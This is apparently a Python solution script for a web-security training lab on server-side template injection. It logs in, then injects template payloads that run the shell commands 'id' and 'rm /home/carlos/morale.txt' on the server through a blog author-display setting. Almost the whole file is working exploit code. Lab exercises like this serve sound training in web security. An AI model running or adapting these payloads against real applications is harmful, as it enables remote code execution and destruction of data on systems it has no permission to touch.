# python server_side_template_injection_solution_2.py -t https://0a75003f0487bc2b82af10a5001100fa.web-security-academy.net/ -u wiener -p peter --proxy http://127.0.0.1:8080

import httpx
import re
import argparse
import urllib.parse


class ServerSideTemplateInjectionExploit:
    def __init__(self, target_url, username, password, proxy=None):
        self.url = target_url.rstrip('/')
        self.username = username
        self.password = password

        self.session = httpx.Client(
            http2=True,
            timeout=30,
            verify=False,
            proxy=proxy,
            follow_redirects=False
        )

        if proxy:
            print(f"[*] Proxy Traffic: {proxy}")

    def extract_csrf_token(self, html_text):
        """Extract CSRF token from HTML"""
        match = re.findall(r"(?<=name=\"csrf\"\svalue=\")[^\"]+", html_text)
        return match[0] if match else None

    def login(self, username, password, follow_redirects=False):
        """Login to the application"""
        login_url = f"{self.url}/login"
        res = self.session.get(login_url)
        csrf_token = self.extract_csrf_token(res.text)
        
        data = {
            "username": username,
            "password": password,
            "csrf": csrf_token
        }
        
        res = self.session.post(login_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /login → {res.status_code}")
        return res

    def change_blog_post_author_display(self, payload, follow_redirects=False):
        """Inject payload into blog-post-author-display parameter"""
        change_url = f"{self.url}/my-account/change-blog-post-author-display"
        
        # Get CSRF token from my-account page
        res_get = self.session.get(f"{self.url}/my-account")
        csrf_token = self.extract_csrf_token(res_get.text)
        
        if not csrf_token:
            print("[-] Cannot find CSRF token")
            return None
        
        data = {
            "blog-post-author-display": payload,
            "csrf": csrf_token
        }
        
        res = self.session.post(change_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /my-account/change-blog-post-author-display → {res.status_code}")
        return res

    def get_post(self, post_id, follow_redirects=False):
        """Access a post to trigger template rendering"""
        post_url = f"{self.url}/post?postId={post_id}"
        res = self.session.get(post_url, follow_redirects=follow_redirects)
        return res

    def get_first_post_id(self, follow_redirects=False):
        url = f"{self.url}/"
        res = self.session.get(url, follow_redirects=follow_redirects)
        match = re.findall(r"(?<=class=\"blog-post\">)\s*<a\shref=\"(.*?)(?=\"><img)", res.text, re.DOTALL)
        print(f"DEBUG: {match}")
        if match:
            post_id = match[-1].split('=')[1]
            print(f"[+] First post_id: {int(post_id)}")
            return int(post_id)
        return None

    def create_comment_post(self, post_id, comment, follow_redirects=False):
        post_url = f"{self.url}/post?postId={post_id}"
        res_get = self.session.get(post_url, follow_redirects=follow_redirects)
        
        if res_get.status_code != 200:
            print(f"[-] Cannot access post {post_id}: {res_get.status_code}")
            return None
        
        csrf_token = self.extract_csrf_token(res_get.text)
        if not csrf_token:
            print("[-] Cannot find CSRF token in post page")
            return None
        
        comment_url = f"{self.url}/post/comment"
        data = {
            "csrf": csrf_token,
            "postId": post_id,
            "comment": comment
        }
        
        res = self.session.post(comment_url, data=data, follow_redirects=follow_redirects)
        print(f"[*] POST /post/comment (postId={post_id}) → {res.status_code}")
        
        return res


def main():
    parser = argparse.ArgumentParser(description="Lab: Basic server-side template injection (code context)")
    parser.add_argument("-t", "--target", required=True, help="Target URL (e.g. https://xxx.web-security-academy.net)")
    parser.add_argument("-u", "--username", required=True, help="Valid username (wiener)")
    parser.add_argument("-p", "--password", required=True, help="Valid password (peter)")
    parser.add_argument("--proxy", default=None, help="Proxy URL (e.g. http://127.0.0.1:8080)")
    args = parser.parse_args()

    exploit_bot = ServerSideTemplateInjectionExploit(
        args.target,
        args.username,
        args.password,
        args.proxy
    )

    # Step 1: Login
    print(f"\n[*] STEP 1: Login {exploit_bot.username}:{exploit_bot.password}")
    res = exploit_bot.login(exploit_bot.username, exploit_bot.password)
    if res.status_code != 302:
        print(f"[-] Login failed: {res.status_code}")
        return

    print(f"\n[*] STEP 2: Get first post_id")
    post_id = exploit_bot.get_first_post_id()

    print("\n[*] STEP 3: Create a comment to trigger template rendering")
    comment_text = "test comment"
    res_comment = exploit_bot.create_comment_post(post_id, comment_text)
    if res_comment and res_comment.status_code == 302:
        print("[+] Comment created successfully")
    else:
        print("[-] Failed to create comment")

    # Step 4: Test lệnh id để xác nhận RCE
    print("\n[*] STEP 4: Test command execution with 'id'")
    # Payload: đóng ngoặc nhọn hiện tại }} rồi chèn code Python
    payload_id = "user}}{% import os %}{{ os.system('id') }}"
    res = exploit_bot.change_blog_post_author_display(payload_id)
    
    if res and res.status_code == 302:
        # Truy cập post để trigger render (postId=1 có thể không tồn tại, ta dùng postId=10 như writeup)
        # Nhưng cần biết postId chính xác. Trong writeup, postId=10.
        # Để chắc chắn, ta có thể lấy postId từ trang chủ hoặc dùng một post bất kỳ.
        # Tạm thời dùng postId=10.
        res_post = exploit_bot.get_post(post_id=post_id, follow_redirects=True)
        print(f"[*] GET /post?postId=10 → {res_post.status_code}")
        
        # Kiểm tra output của lệnh id
        if "uid=" in res_post.text:
            print("[+] Command execution confirmed!")
        else:
            print("[-] Command execution failed or output not found")

    # Step 5: Xóa file morale.txt của Carlos
    print("\n[*] STEP 5: Delete /home/carlos/morale.txt")
    payload_delete = "user}}{% import os %}{{ os.system('rm /home/carlos/morale.txt') }}"
    res = exploit_bot.change_blog_post_author_display(payload_delete)
    
    if res and res.status_code == 302:
        # Trigger render lại
        exploit_bot.get_post(post_id=post_id, follow_redirects=True)
        print("[+] Delete command sent")

    # Step 6: Kiểm tra solve
    print("\n[*] STEP 6: Check if lab is solved")
    res_home = exploit_bot.session.get(f"{exploit_bot.url}/", follow_redirects=True)
    if "Congratulations, you solved the lab!" in res_home.text:
        print("[*] Solved lab!")
    else:
        print("[-] Lab not solved yet. Check manually.")


if __name__ == "__main__":
    main()